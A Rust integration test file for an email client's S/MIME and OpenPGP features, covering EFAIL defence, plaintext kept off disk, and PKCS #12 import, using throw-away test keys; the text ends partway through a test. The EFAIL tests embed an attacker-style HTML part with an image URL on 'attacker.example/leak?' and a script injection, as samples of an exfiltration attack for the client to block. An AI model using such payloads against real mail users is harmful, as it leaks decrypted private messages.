//! email-encryption spec through the engine: S/MIME and OpenPGP sending and reading via key
//! providers, EFAIL defence, plaintext kept out of disk and index, PKCS #12 import.
//!
//! The providers are software stand-ins holding the throw-away keys of `testdata/crypto` (the
//! Windows CNG and `gpg-agent` adapters are tested in `platform-win`).
#![allow(clippy::unwrap_used, clippy::expect_used, clippy::panic, clippy::indexing_slicing)]

mod support;

use std::sync::{Arc, Mutex};

use pgp::composed::{Deserializable, PlainSessionKey, SignedSecretKey};
use pgp::crypto::hash::HashAlgorithm;
use pgp::types::{
    DecryptionKey, EskType, KeyDetails, Mpi, Password, PkeskBytes, PlainSecretParams, SecretParams, SignatureBytes,
    SigningKey,
};
use rsa::pkcs8::DecodePrivateKey;
use rsa::{Pkcs1v15Encrypt, Pkcs1v15Sign, RsaPrivateKey};
use support::{FakeServer, Flavor, Harness};
use vietmail_core_types::{
    AccountId, DisplayBlock, EmailAddress, ErrorCode, ImageState, MessageId, PlatformService, RecipientKeyProblem, SignatureCoverage,
    SignatureStatus, UtcTimestamp,
};
use vietmail_engine::{
    Command, CommandResult, CryptoDeps, Draft, DraftContent, DraftKind, MessageView, Pkcs12Password, Query, QueryResult,
    SecureProtocol, SecurityOptions, SendSchedule, SmimeDeps,
};
use vietmail_mime_codec::{ParseLimits, SecurePart, SignatureProtocol, secure_parts};
use vietmail_openpgp::{KeyOrigin, OwnKey, PublicKeyring};
use vietmail_ports::{
    CertChainVerifier, CertMetadata, ChainVerdict, KeyEncryptionAlgorithm, KeyHandle, KeyInfo, KeyProvider,
    RevocationMode, SecretBytes, SecretString, SignatureAlgorithm,
};
use zeroize::Zeroizing;

/// 2027-06-01: after the fixture keys were made, before they expire.
const NOW_MS: i64 = 1_811_808_000_000;
const SECRET: &str = "XANHLAM42";
const PASSWORD: &str = "mật-khẩu-thử";

fn fx(path: &str) -> Vec<u8> {
    std::fs::read(format!("{}/../../testdata/crypto/{path}", env!("CARGO_MANIFEST_DIR"))).unwrap()
}

fn hex(b: &[u8]) -> String {
    b.iter().map(|x| format!("{x:02X}")).collect()
}

fn addr(a: &str) -> EmailAddress {
    EmailAddress { name: None, addr: a.to_owned() }
}

// ---- software key providers ---------------------------------------------------------------

/// Stand-in for Windows CNG: RSA keys by name.
#[derive(Default)]
struct SoftSmime {
    keys: Vec<(String, Vec<u8>, RsaPrivateKey)>,
}

impl SoftSmime {
    fn with(names: &[&str]) -> Self {
        let keys = names
            .iter()
            .map(|n| {
                let key = RsaPrivateKey::from_pkcs8_der(&fx(&format!("smime/{n}.key.der"))).unwrap();
                ((*n).to_owned(), fx(&format!("smime/{n}.der")), key)
            })
            .collect();
        Self { keys }
    }

    fn key(&self, handle: &KeyHandle) -> Result<&RsaPrivateKey, ErrorCode> {
        self.keys.iter().find(|k| k.0 == handle.0).map(|k| &k.2).ok_or(ErrorCode::CryptoIdentityMissing)
    }
}

impl KeyProvider for SoftSmime {
    fn list_keys(&self) -> Result<Vec<KeyInfo>, ErrorCode> {
        Ok(self.keys.iter().map(|(n, der, _)| KeyInfo { handle: KeyHandle(n.clone()), public: der.clone() }).collect())
    }

    fn sign_digest(&self, key: &KeyHandle, algorithm: SignatureAlgorithm, digest: &[u8]) -> Result<Vec<u8>, ErrorCode> {
        assert_eq!(algorithm, SignatureAlgorithm::RsaPkcs1Sha256);
        Ok(self.key(key)?.sign(Pkcs1v15Sign::new::<sha2::Sha256>(), digest).unwrap())
    }

    fn decrypt_key(&self, key: &KeyHandle, algorithm: KeyEncryptionAlgorithm, wrapped: &[u8]) -> Result<SecretBytes, ErrorCode> {
        assert_eq!(algorithm, KeyEncryptionAlgorithm::RsaPkcs1v15);
        self.key(key)?.decrypt(Pkcs1v15Encrypt, wrapped).map(Zeroizing::new).map_err(|_| ErrorCode::CryptoDecryptionFailed)
    }
}

/// Stand-in for CryptoAPI: every chain anchors (revocation not checked); `.p12` import records
/// the password it was given and "imports" Alice's certificate.
#[derive(Default)]
struct SoftChain {
    passwords_seen: Mutex<Vec<String>>,
}

impl CertChainVerifier for SoftChain {
    fn verify_email_protection(&self, _: &[u8], _: &[Vec<u8>], _: UtcTimestamp, _: RevocationMode) -> Result<ChainVerdict, ErrorCode> {
        Ok(ChainVerdict { trusted: true, revocation_checked: false, failure: None })
    }

    fn import_pkcs12(&self, pfx: &[u8], password: &SecretString) -> Result<CertMetadata, ErrorCode> {
        assert_eq!(pfx, fx("smime/alice.p12").as_slice());
        self.passwords_seen.lock().unwrap().push(password.to_string());
        Ok(vietmail_smime::certificate_info(&fx("smime/alice.der")).unwrap().metadata)
    }
}

/// Stand-in for `gpg-agent`: OpenPGP secret keys, handles = (sub)key fingerprints.
struct SoftAgent {
    keys: Vec<SignedSecretKey>,
}

impl SoftAgent {
    fn with(names: &[&str]) -> Self {
        let keys = names
            .iter()
            .map(|n| SignedSecretKey::from_reader_single(fx(&format!("pgp/{n}.sec.asc")).as_slice()).unwrap().0)
            .collect();
        Self { keys }
    }
}

/// The signing and decryption handles of a fixture key.
fn pgp_handles(name: &str) -> (KeyHandle, KeyHandle) {
    let k = SignedSecretKey::from_reader_single(fx(&format!("pgp/{name}.sec.asc")).as_slice()).unwrap().0;
    let enc = k.secret_subkeys.iter().find(|s| s.key.algorithm().can_encrypt()).unwrap();
    (KeyHandle(hex(k.primary_key.fingerprint().as_bytes())), KeyHandle(hex(enc.key.fingerprint().as_bytes())))
}

/// A public key as `gpg-agent` lists it (`READKEY`): a canonical S-expression with its
/// modulus or its public point.
fn agent_sexp(key: &impl KeyDetails) -> Vec<u8> {
    use pgp::ser::Serialize;
    let bytes = key.public_params().to_bytes().unwrap();
    let (kind, mpi) = match key.public_params() {
        pgp::types::PublicParams::RSA(_) => ("rsa", &bytes[..]),
        // Curve OID (length, then OID), then the point.
        _ => ("ecc", &bytes[1 + usize::from(bytes[0])..]),
    };
    let len = usize::from(u16::from_be_bytes([mpi[0], mpi[1]])).div_ceil(8);
    let value = &mpi[2..2 + len];
    let name = if kind == "rsa" { "n" } else { "q" };
    let mut out = format!("(10:public-key(3:{kind}(1:{name}{}:", value.len()).into_bytes();
    out.extend_from_slice(value);
    out.extend_from_slice(b")))");
    out
}

impl KeyProvider for SoftAgent {
    fn list_keys(&self) -> Result<Vec<KeyInfo>, ErrorCode> {
        let mut keys = Vec::new();
        for k in &self.keys {
            keys.push(KeyInfo { handle: KeyHandle(hex(k.primary_key.fingerprint().as_bytes())), public: agent_sexp(&k.primary_key) });
            for sub in &k.secret_subkeys {
                keys.push(KeyInfo { handle: KeyHandle(hex(sub.key.fingerprint().as_bytes())), public: agent_sexp(&sub.key) });
            }
        }
        Ok(keys)
    }

    fn sign_digest(&self, key: &KeyHandle, _: SignatureAlgorithm, digest: &[u8]) -> Result<Vec<u8>, ErrorCode> {
        let k = self.keys.iter().find(|k| hex(k.primary_key.fingerprint().as_bytes()) == key.0).ok_or(ErrorCode::CryptoIdentityMissing)?;
        let pad = |m: &Mpi| {
            let mut v = vec![0u8; 32usize.saturating_sub(m.as_ref().len())];
            v.extend_from_slice(m.as_ref());
            v
        };
        Ok(match SigningKey::sign(&k.primary_key, &Password::empty(), HashAlgorithm::Sha256, digest).unwrap() {
            SignatureBytes::Mpis(m) if m.len() == 2 => [pad(&m[0]), pad(&m[1])].concat(),
            SignatureBytes::Mpis(m) => m[0].as_ref().to_vec(),
            SignatureBytes::Native(b) => b.to_vec(),
        })
    }

    fn decrypt_key(&self, key: &KeyHandle, algorithm: KeyEncryptionAlgorithm, wrapped: &[u8]) -> Result<SecretBytes, ErrorCode> {
        let sub = self
            .keys
            .iter()
            .flat_map(|k| k.secret_subkeys.iter())
            .find(|s| hex(s.key.fingerprint().as_bytes()) == key.0)
            .ok_or(ErrorCode::CryptoNoDecryptionKey)?;
        match algorithm {
            KeyEncryptionAlgorithm::RsaPkcs1v15 => {
                let values = PkeskBytes::Rsa { mpi: Mpi::from_slice(wrapped) };
                let sk = sub.key.decrypt(&Password::empty(), &values, EskType::V3_4).unwrap().unwrap();
                let PlainSessionKey::V3_4 { sym_alg, key } = &sk else { panic!() };
                let sum = key.as_ref().iter().fold(0u16, |a, b| a.wrapping_add(u16::from(*b)));
                Ok(Zeroizing::new([&[u8::from(*sym_alg)][..], key.as_ref(), &sum.to_be_bytes()].concat()))
            }
            _ => {
                let SecretParams::Plain(PlainSecretParams::ECDH(pgp::crypto::ecdh::SecretKey::Curve25519Legacy(s))) =
                    sub.key.secret_params()
                else {
                    panic!("not cv25519")
                };
                let eph: [u8; 32] = wrapped[1..].try_into().unwrap();
                let shared = x25519_dalek::StaticSecret::from(*s.as_bytes()).diffie_hellman(&x25519_dalek::PublicKey::from(eph));
                Ok(Zeroizing::new(shared.as_bytes().to_vec()))
            }
        }
    }
}

// ---- helpers ------------------------------------------------------------------------------

struct World {
    h: Harness,
    server: Arc<FakeServer>,
    alice: AccountId,
    chain: Arc<SoftChain>,
}

/// Alice's account, with Alice's S/MIME and OpenPGP keys in the providers (and Bob's, so the
/// tests can play Bob's side with the same stand-ins).
async fn world() -> World {
    world_with_crypto(true, true).await
}

async fn world_with_crypto(smime: bool, pgp: bool) -> World {
    let chain = Arc::new(SoftChain::default());
    let crypto = CryptoDeps {
        smime: smime.then(|| SmimeDeps {
            smime_keys: Arc::new(SoftSmime::with(&["alice", "bob"])),
            chain: Arc::clone(&chain) as Arc<dyn CertChainVerifier>,
            revocation: RevocationMode::Offline,
        }),
        pgp: pgp.then(|| Arc::new(SoftAgent::with(&["alice", "bob"])) as Arc<dyn KeyProvider>),
    };
    let h = Harness::with_crypto(crypto, NOW_MS);
    let server = FakeServer::new(Flavor::Jmap, "alice@example.com");
    let alice = h.add("alice@example.com", Flavor::Jmap.provider(), &server).await;
    h.sync(alice).await;
    World { h, server, alice, chain }
}

fn headers(subject: &str, id: &str) -> String {
    format!(
        "From: Bob <bob@example.com>\r\nTo: alice@example.com\r\nSubject: {subject}\r\nMessage-ID: <{id}@example.com>\r\n\
         Date: Tue, 01 Jun 2027 08:00:00 +0700\r\n"
    )
}

/// Bob's PGP/MIME message to Alice: `inner` signed by Bob and encrypted to Alice.
fn pgp_from_bob(inner: &str) -> Vec<u8> {
    let agent = SoftAgent::with(&["bob"]);
    let (s, d) = pgp_handles("bob");
    let bob_pub = fx("pgp/bob.pub.asc");
    let bob = OwnKey { provider: &agent, certificate: &bob_pub, signing: &s, decryption: &d };
    vietmail_openpgp::encrypt_entity(inner.as_bytes(), &[fx("pgp/alice.pub.asc").as_slice()], &bob, true).unwrap()
}

async fn deliver_and_sync(w: &World, raw: Vec<u8>, subject: &str) -> MessageId {
    w.server.deliver(raw, &["Inbox"], UtcTimestamp::from_millis(NOW_MS - 3_600_000));
    w.h.sync(w.alice).await;
    let inbox = w.h.role(w.alice, vietmail_core_types::MailboxRole::Inbox);
    w.h.by_subject(w.alice, inbox, subject).id
}

async fn read(w: &World, message: MessageId) -> MessageView {
    match w.h.exec(Command::ReadMessage { account: w.alice, message }).await {
        CommandResult::Reading { view } => *view,
        other => panic!("{other:?}"),
    }
}

async fn set_pgp_identity(w: &World) {
    let (signing, decryption) = pgp_handles("alice");
    w.h.exec(Command::SetPgpIdentity { account: w.alice, certificate: fx("pgp/alice.pub.asc"), signing, decryption }).await;
}

fn image_states(blocks: &[DisplayBlock]) -> Vec<ImageState> {
    vietmail_html_blocks::images(blocks).into_iter().map(|(_, s)| s).collect()
}

fn boundaries(blocks: &[DisplayBlock]) -> Vec<bool> {
    blocks.iter().filter_map(|b| if let DisplayBlock::PartBoundary { decrypted, .. } = b { Some(*decrypted) } else { None }).collect()
}

fn text_of(blocks: &[DisplayBlock]) -> String {
    format!("{blocks:?}")
}

async fn new_draft(w: &World, to: &str, text: &str, security: SecurityOptions) -> Draft {
    let CommandResult::Draft { draft } = w.h.exec(Command::CreateDraft { account: w.alice, kind: DraftKind::New }).await else { panic!() };
    let content = DraftContent { to: vec![addr(to)], subject: "Báo cáo".into(), text: text.into(), security, ..DraftContent::default() };
    let CommandResult::Draft { draft } = w.h.exec(Command::UpdateDraft { account: w.alice, draft: draft.id, content }).await else { panic!() };
    *draft
}

/// Sends a draft now and returns the bytes handed to the server.
async fn send_now(w: &World, draft: &Draft) -> Vec<u8> {
    w.h.exec(Command::Send { account: w.alice, draft: draft.id, schedule: SendSchedule::Now, acknowledge_no_attachment: false }).await;
    w.h.exec(Command::ProcessOutbox { account: w.alice }).await;
    w.server.st().submitted.last().unwrap().raw.clone()
}

/// Searches every file under the engine's data directory (the store's lock file, held open
/// with a byte-range lock and empty, is the only one that cannot be read).
fn disk_contains(dir: &std::path::Path, needle: &[u8]) -> bool {
    let (mut stack, mut read) = (vec![dir.to_path_buf()], 0);
    while let Some(d) = stack.pop() {
        for e in std::fs::read_dir(d).unwrap().flatten() {
            let p = e.path();
            if p.is_dir() {
                stack.push(p);
            } else if let Ok(bytes) = std::fs::read(&p) {
                read += 1;
                if bytes.windows(needle.len()).any(|w| w == needle) {
                    return true;
                }
            }
        }
    }
    assert!(read >= 2, "the store's files were searched");
    false
}

// ---- email-encryption › Phòng thủ EFAIL khi đọc và trả lời thư đã giải mã

#[tokio::test(flavor = "multi_thread")]
async fn decrypted_mail_never_loads_remote_images_and_each_part_renders_alone_even_when_allowed() {
    let w = world().await;
    set_pgp_identity(&w).await;
    w.h.exec(Command::AllowRemoteImages { account: w.alice, sender: "Bob@Example.com".into(), allow: true }).await;
    // Remote images on for all mail ("Luôn hiện"; the default asks first): only the EFAIL rule
    // may block them below.
    let vietmail_engine::QueryResult::SecurityPolicy { policy } =
        w.h.query(vietmail_engine::Query::SecurityPolicy { account: w.alice }).await
    else {
        panic!("security policy")
    };
    let policy = vietmail_engine::SecurityPolicy { remote_images: vietmail_engine::RemoteImagesMode::Always, ..policy };
    w.h.exec(Command::SetSecurityPolicy { account: w.alice, policy }).await;

    // The control: a plain message from Bob does load remote images once allowed.
    let plain = format!(
        "{}MIME-Version: 1.0\r\nContent-Type: text/html; charset=utf-8\r\n\r\n<p>Ảnh <img src=\"https://cdn.example/a.png\"></p>\r\n",
        headers("Thư thường", "plain")
    );
    let id = deliver_and_sync(&w, plain.into_bytes(), "Thư thường").await;
    assert_eq!(image_states(&read(&w, id).await.blocks), vec![ImageState::RemoteAllowed]);

    // EFAIL shape: an attacker-controlled clear HTML part wrapped around the encrypted part.
    let inner = format!(
        "Content-Type: text/html; charset=utf-8\r\n\r\n<p>Mật khẩu kho: <b>{SECRET}</b> <img src=\"https://tracker.example/t.gif\"></p>\r\n"
    );
    let encrypted = pgp_from_bob(&inner);
    let mut raw = format!(
        "{}MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"outer\"\r\n\r\n--outer\r\n\
         Content-Type: text/html; charset=utf-8\r\n\r\n<p>Xem <img src=\"https://attacker.example/leak?\"></p>\r\n--outer\r\n",
        headers("Thư mật", "efail")
    )
    .into_bytes();
    raw.extend_from_slice(&encrypted);
    raw.extend_from_slice(b"\r\n--outer--\r\n");
    let id = deliver_and_sync(&w, raw, "Thư mật").await;
    let view = read(&w, id).await;

    assert!(view.decrypted && view.problems.is_empty(), "{:?}", view.problems);
    assert!(text_of(&view.blocks).contains(SECRET), "decrypted text shown");
    assert_eq!(boundaries(&view.blocks), vec![false, true], "clear and decrypted parts rendered separately");
    let states = image_states(&view.blocks);
    assert_eq!(states.len(), 2);
    assert!(states.iter().all(|s| *s == ImageState::Blocked), "no remote load on a decrypted message: {states:?}");
    // The signature inside covers only part of what is shown.
    assert_eq!(view.signatures.len(), 1);
    assert_eq!(view.signatures[0].report.coverage, SignatureCoverage::Partial);
    assert_ne!(view.signatures[0].report.status, SignatureStatus::Verified);
}

/// email-messaging › In một email thông thường và một email có cờ cô lập bảo mật (decrypted).
#[tokio::test(flavor = "multi_thread")]
async fn printing_decrypted_mail_never_loads_remote_images_and_lists_the_encrypted_files() {
    let w = world().await;
    set_pgp_identity(&w).await;
    w.h.exec(Command::AllowRemoteImages { account: w.alice, sender: "bob@example.com".into(), allow: true }).await;
    let inner = format!(
        "Content-Type: multipart/mixed; boundary=\"in\"\r\n\r\n--in\r\nContent-Type: text/html; charset=utf-8\r\n\r\n\
         <script>leak()</script><p>Mã kho: <b>{SECRET}</b> <img src=\"https://tracker.example/t.gif\"></p>\r\n--in\r\n\
         Content-Type: application/pdf\r\nContent-Disposition: attachment; filename=\"hop-dong.pdf\"\r\n\r\n%PDF-1.4\r\n--in--\r\n"
    );
    let mut raw = format!(
        "{}MIME-Version: 1.0\r\nContent-Type: multipart/mixed; boundary=\"outer\"\r\n\r\n--outer\r\n\
         Content-Type: text/html; charset=utf-8\r\n\r\n<p>Xem <img src=\"https://attacker.example/leak?\"></p>\r\n--outer\r\n",
        headers("Hợp đồng mật", "print-efail")
    )
    .into_bytes();
    raw.extend_from_slice(&pgp_from_bob(&inner));
    raw.extend_from_slice(b"\r\n--outer--\r\n");
    let id = deliver_and_sync(&w, raw, "Hợp đồng mật").await;

    let CommandResult::Print { document, html } = w.h.exec(Command::ExportPrint { account: w.alice, message: id }).await else {
        panic!()
    };
    assert!(html.contains(SECRET), "the decrypted text is printed");
    assert_eq!(document.attachments.iter().map(|a| a.as_str()).collect::<Vec<_>>(), vec!["hop-dong.pdf"]);
    assert!(html.contains("<th>Tệp đính kèm:</th><td>hop-dong.pdf</td>"));
    let lower = html.to_ascii_lowercase();
    assert!(!lower.contains("<script") && !lower.contains("<img"), "no code, no remote image: {html}");
    assert!(html.contains("img-src 'none'") && !html.contains("tracker.example") && !html.contains("attacker.example"));

    // Agents and AI get no text of an encrypted message at all.
    assert_eq!(
        w.h.query(Query::MessageText { account: w.alice, message: id }).await,
        QueryResult::MessageText { text: None }
    );
}

#[tokio::test(flavor = "multi_thread")]
async fn replying_to_encrypted_mail_defaults_to_encryption_and_quotes_no_plaintext() {
    let w = world().await;
    set_pgp_identity(&w).await;
    let raw = [headers("Hợp đồng", "reply").as_bytes(), &pgp_from_bob(&format!("Content-Type: text/plain; charset=utf-8\r\n\r\nSố hợp đồng {SECRET}\r\n"))].concat();
    let id = deliver_and_sync(&w, raw, "Hợp đồng").await;
    let CommandResult::Draft { draft } =
        w.h.exec(Command::CreateDraft { account: w.alice, kind: DraftKind::Reply { message: id, all: false } }).await
    else {
        panic!()
    };
    assert_eq!(draft.content.security, SecurityOptions { protocol: Some(SecureProtocol::OpenPgp), sign: false, encrypt: true });
    assert!(!draft.content.text.contains(SECRET) && draft.content.html.is_none());
    assert_eq!(draft.content.to, vec![EmailAddress { name: Some("Bob".into()), addr: "bob@example.com".into() }]);
}

// ---- email-encryption › bản rõ chỉ tồn tại trong RAM

#[tokio::test(flavor = "multi_thread")]
async fn decrypted_plaintext_never_reaches_blobs_store_or_search_index() {
    let w = world().await;
    set_pgp_identity(&w).await;
    let raw = [headers("Bảng lương", "salary").as_bytes(), &pgp_from_bob(&format!("Content-Type: text/plain; charset=utf-8\r\n\r\nLương tháng: {SECRET}\r\n"))].concat();
    let id = deliver_and_sync(&w, raw, "Bảng lương").await;
    assert!(text_of(&read(&w, id).await.blocks).contains(SECRET));
    let QueryResult::Messages { messages } = w.h.query(Query::Search { account: w.alice, query: SECRET.into(), mailbox: None }).await else {
        panic!()
    };
    assert!(messages.is_empty(), "the index never saw the plaintext");
    assert!(disk_contains(w.h.dir.path(), "Bảng lương".as_bytes()), "the scan does see the stored message");
    assert!(!disk_contains(w.h.dir.path(), SECRET.as_bytes()), "no plaintext on disk");
}

// ---- email-encryption › Ký và mã hóa PGP/MIME qua gpg-agent (engine side)

#[tokio::test(flavor = "multi_thread")]
async fn pgp_send_needs_a_confirmed_key_then_encrypts_to_recipient_and_sender() {
    let w = world_with_crypto(false, true).await;
    set_pgp_identity(&w).await;
    let CommandResult::Keys { fingerprints } = w.h.exec(Command::ImportPublicKey { account: w.alice, data: fx("pgp/bob.pub.asc") }).await
    else {
        panic!()
    };
    let security = SecurityOptions { protocol: Some(SecureProtocol::OpenPgp), sign: true, encrypt: true };
    let draft = new_draft(&w, "bob@example.com", &format!("Gửi Bob {SECRET}"), security).await;
    assert_eq!(
        w.h.try_exec(Command::Send { account: w.alice, draft: draft.id, schedule: SendSchedule::Now, acknowledge_no_attachment: false }).await.unwrap_err(),
        ErrorCode::CryptoRecipientKey { address: "bob@example.com".into(), problem: RecipientKeyProblem::Unconfirmed }
    );
    assert!(w.server.st().submitted.is_empty());
    w.h.exec(Command::ConfirmKeyFingerprint { account: w.alice, fingerprint: fingerprints[0].clone() }).await;
    let sent = send_now(&w, &draft).await;
    assert!(!sent.windows(SECRET.len()).any(|x| x == SECRET.as_bytes()), "sent encrypted");

    let SecurePart::PgpEncrypted { data } = secure_parts(&sent, &ParseLimits::default()).unwrap().remove(0) else { panic!() };
    let mut keyring = PublicKeyring::default();
    let fps = keyring.add(&fx("pgp/alice.pub.asc"), KeyOrigin::Imported).unwrap();
    keyring.confirm(&fps[0]).unwrap();
    let from = [addr("alice@example.com")];
    let ctx = vietmail_openpgp::VerifyContext { from: &from, keyring: &keyring, now: UtcTimestamp::from_millis(NOW_MS), coverage: SignatureCoverage::Whole };
    let agent = SoftAgent::with(&["alice", "bob"]);
    for name in ["bob", "alice"] {
        let (s, d) = pgp_handles(name);
        let cert = fx(&format!("pgp/{name}.pub.asc"));
        let own = OwnKey { provider: &agent, certificate: &cert, signing: &s, decryption: &d };
        let out = vietmail_openpgp::decrypt(&data, &own, &ctx).unwrap();
        assert!(String::from_utf8_lossy(&out.entity).contains(SECRET), "{name} can read it");
        assert_eq!(out.signature.unwrap().unwrap().report.status, SignatureStatus::Verified);
    }
}

// ---- email-encryption › Ký, mã hóa khi gửi và giải mã khi nhận thư S/MIME qua kho khóa hệ điều hành

#[tokio::test(flavor = "multi_thread")]
async fn smime_signs_verifies_encrypts_and_decrypts_without_a_pgp_provider() {
    let w = world_with_crypto(true, false).await;
    let CommandResult::Certificate { metadata } = w
        .h
        .exec(Command::ImportPkcs12 { account: w.alice, pfx: fx("smime/alice.p12"), password: Pkcs12Password::new(PASSWORD.into()) })
        .await
    else {
        panic!()
    };
    assert_eq!(metadata, vietmail_smime::certificate_info(&fx("smime/alice.der")).unwrap().metadata);
    assert_eq!(*w.chain.passwords_seen.lock().unwrap(), vec![PASSWORD.to_owned()]);

    // Bob's signed mail: verified, and his certificate is collected for replying encrypted.
    let bob_keys = SoftSmime::with(&["bob"]);
    let bob_cert = fx("smime/bob.der");
    let bob = vietmail_smime::Signer { provider: &bob_keys, key: &KeyHandle("bob".into()), certificate: &bob_cert, chain: &[] };
    let entity = "Content-Type: text/plain; charset=utf-8\r\n\r\nXin chào Alice\r\n".as_bytes();
    let signed = vietmail_smime::sign_entity(entity, &bob, UtcTimestamp::from_millis(NOW_MS - 7_200_000)).unwrap();
    let raw = [headers("Chào", "smime").as_bytes(), b"MIME-Version: 1.0\r\n", &signed].concat();
    let id = deliver_and_sync(&w, raw, "Chào").await;
    let view = read(&w, id).await;
    assert_eq!(view.signatures.len(), 1, "{view:?}");
    assert_eq!(view.signatures[0].report.status, SignatureStatus::Verified);
    assert!(!view.signatures[0].report.revocation_checked);

    let alice_cert = fx("smime/alice.der");
    let encrypted = vietmail_smime::encrypt_entity(&signed, &[&alice_cert], vietmail_smime::ContentCipher::Aes256Gcm).unwrap();
    let raw = [headers("Thu mat", "smime-encrypted").as_bytes(), b"MIME-Version: 1.0\r\n", &encrypted].concat();
    let id = deliver_and_sync(&w, raw, "Thu mat").await;
    let view = read(&w, id).await;
    assert!(view.decrypted, "{view:?}");
    assert_eq!(view.signatures[0].report.status, SignatureStatus::Verified);

    // Carol never wrote: no certificate, no encrypted mail.
    let security = SecurityOptions { protocol: Some(SecureProtocol::Smime), sign: true, encrypt: true };
    let to_carol = new_draft(&w, "carol@example.com", "x", security).await;
    assert_eq!(
        w.h.try_exec(Command::Send { account: w.alice, draft: to_carol.id, schedule: SendSchedule::Now, acknowledge_no_attachment: false }).await.unwrap_err(),
        ErrorCode::CryptoRecipientKey { address: "carol@example.com".into(), problem: RecipientKeyProblem::Missing }
    );

    let draft = new_draft(&w, "bob@example.com", &format!("Gửi Bob {SECRET}"), security).await;
    let sent = send_now(&w, &draft).await;
    assert!(!sent.windows(SECRET.len()).any(|x| x == SECRET.as_bytes()));
    let SecurePart::SmimeOpaque { der } = secure_parts(&sent, &ParseLimits::default()).unwrap().remove(0) else { panic!() };
    let both = SoftSmime::with(&["alice", "bob"]);
    for name in ["bob", "alice"] {
        let keys = [KeyInfo { handle: KeyHandle(name.into()), public: fx(&format!("smime/{name}.der")) }];
        let inner = vietmail_smime::decrypt(&der, &both, &keys).unwrap();
        let SecurePart::Signed { protocol: SignatureProtocol::Smime, content, signature } =
            secure_parts(&inner, &ParseLimits::default()).unwrap().remove(0)
        else {
            panic!()
        };
        assert!(String::from_utf8_lossy(&content).contains(SECRET), "{name} can read it");
        let from = [addr("alice@example.com")];
        let chain = SoftChain::default();
        let ctx = vietmail_smime::VerifyContext {
            from: &from,
            now: UtcTimestamp::from_millis(NOW_MS),
            revocation: RevocationMode::Offline,
            chain: &chain,
            coverage: SignatureCoverage::Whole,
        };
        assert_eq!(vietmail_smime::verify_detached(&content, &signature, &ctx).unwrap().report.status, SignatureStatus::Verified);
    }
}

// ---- email-encryption › Nhập tệp chứng thư PKCS#12 và xóa mật khẩu khỏi RAM (engine side)

#[tokio::test(flavor = "multi_thread")]
async fn the_pkcs12_password_is_never_printed_serialized_or_stored() {
    let w = world().await;
    let cmd = Command::ImportPkcs12 { account: w.alice, pfx: fx("smime/alice.p12"), password: Pkcs12Password::new(PASSWORD.into()) };
    assert!(!format!("{cmd:?}").contains(PASSWORD));
    let json = serde_json::to_string(&cmd).unwrap();
    assert!(!json.contains(PASSWORD), "{json}");
    w.h.exec(cmd).await;
    assert!(!disk_contains(w.h.dir.path(), PASSWORD.as_bytes()));
    assert!(!disk_contains(w.h.dir.path(), &fx("smime/alice.p12")[..64]), "the .p12 itself is not kept");
}

#[tokio::test(flavor = "multi_thread")]
async fn a_certificate_already_in_the_key_provider_can_be_selected_without_import() {
    let w = world_with_crypto(true, false).await;
    let account = w.alice;
    let CommandResult::Certificate { metadata } = w.h.exec(Command::SetSmimeIdentity { account, handle: KeyHandle("alice".into()) }).await else { panic!() };
    assert_eq!(metadata, vietmail_smime::certificate_info(&fx("smime/alice.der")).unwrap().metadata);
    assert!(w.chain.passwords_seen.lock().unwrap().is_empty());
    let security = SecurityOptions { protocol: Some(SecureProtocol::Smime), sign: true, encrypt: false };
    let draft = new_draft(&w, "bob@example.com", "Bản đã ký", security).await;
    let signed = send_now(&w, &draft).await;
    assert!(matches!(
        secure_parts(&signed, &ParseLimits::default()).unwrap().as_slice(),
        [SecurePart::Signed { protocol: SignatureProtocol::Smime, .. }],
    ));
}

#[tokio::test(flavor = "multi_thread")]
async fn openpgp_private_operations_report_a_missing_gpg_agent() {
    let w = world_with_crypto(true, false).await;
    set_pgp_identity(&w).await;
    let expected = ErrorCode::PlatformFailure { service: PlatformService::GpgAgent };
    let security = SecurityOptions { protocol: Some(SecureProtocol::OpenPgp), sign: true, encrypt: false };
    let draft = new_draft(&w, "bob@example.com", "Tin nhắn OpenPGP", security).await;
    let send = Command::Send { account: w.alice, draft: draft.id, schedule: SendSchedule::Now, acknowledge_no_attachment: false };
    assert_eq!(w.h.try_exec(send).await.unwrap_err(), expected);

    let encrypted = pgp_from_bob("Tin mật");
    let raw = [headers("Thu OpenPGP", "pgp-no-agent").as_bytes(), b"MIME-Version: 1.0\r\n", &encrypted].concat();
    let id = deliver_and_sync(&w, raw, "Thu OpenPGP").await;
    let view = read(&w, id).await;
    assert!(!view.decrypted);
    assert_eq!(view.problems, [expected]);
}

// ---- Cài đặt › Bảo mật: chọn khóa và chứng thư của mình

/// The user picks their own exported certificate: the keys are found in `gpg-agent`, and mail
/// to them decrypts.
#[tokio::test(flavor = "multi_thread")]
async fn the_own_openpgp_key_is_found_in_gpg_agent_from_its_certificate() {
    let w = world().await;
    let alice_pub = fx("pgp/alice.pub.asc");
    let fingerprint = vietmail_openpgp::certificate_fingerprint(&alice_pub).unwrap();
    let CommandResult::Keys { fingerprints } =
        w.h.exec(Command::UseOwnPgpKey { account: w.alice, certificate: alice_pub.clone() }).await
    else {
        panic!()
    };
    assert_eq!(fingerprints, std::slice::from_ref(&fingerprint));
    let QueryResult::OwnKeys { pgp, .. } = w.h.query(Query::OwnKeys { account: w.alice }).await else { panic!() };
    assert_eq!(pgp, Some(fingerprint));
    // The handles found are the right ones: Bob's encrypted mail opens.
    let raw = [headers("Bí mật", "own-key").as_bytes(), &pgp_from_bob("Content-Type: text/plain; charset=utf-8\r\n\r\nChào Alice\r\n")].concat();
    let id = deliver_and_sync(&w, raw, "Bí mật").await;
    let view = read(&w, id).await;
    assert!(view.decrypted && view.problems.is_empty(), "{:?}", view.problems);

    // Gpg4win without that secret key, or without gpg-agent at all: refused.
    let bob_only = SoftAgent::with(&["bob"]).list_keys().unwrap();
    assert_eq!(vietmail_openpgp::own_key_handles(&alice_pub, &bob_only), Err(ErrorCode::CryptoIdentityMissing));
    let none = world_with_crypto(true, false).await;
    assert_eq!(
        none.h.try_exec(Command::UseOwnPgpKey { account: none.alice, certificate: alice_pub }).await,
        Err(ErrorCode::PlatformFailure { service: PlatformService::GpgAgent })
    );
}

/// Cài đặt › Bảo mật lists the Windows store's certificates; picking one sets it.
#[tokio::test(flavor = "multi_thread")]
async fn the_windows_store_certificates_are_listed_and_one_can_be_chosen() {
    let w = world().await;
    let QueryResult::OwnKeys { smime, candidates, store_error, .. } = w.h.query(Query::OwnKeys { account: w.alice }).await
    else {
        panic!()
    };
    assert_eq!((smime, store_error), (None, None));
